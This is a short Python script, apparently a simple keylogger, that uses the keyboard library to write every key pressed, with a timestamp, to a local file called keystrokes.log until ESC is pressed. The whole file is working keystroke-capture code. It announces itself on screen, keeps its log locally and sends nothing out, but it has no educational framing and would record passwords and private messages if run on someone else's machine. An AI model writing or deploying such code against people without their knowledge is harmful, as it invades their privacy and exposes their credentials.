import keyboard
from datetime import datetime

LOG_FILE = "keystrokes.log"

def write_log(key):
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    with open(LOG_FILE, "a") as f:
        f.write(f"[{timestamp}] {key}\n")

print("🔐 Keylogger started. Press ESC to stop...")

# Record each key
keyboard.on_press(lambda event: write_log(event.name))

# Stop process when ESC is pressed
keyboard.wait('esc')

print("🛑 Keylogger stopped.")
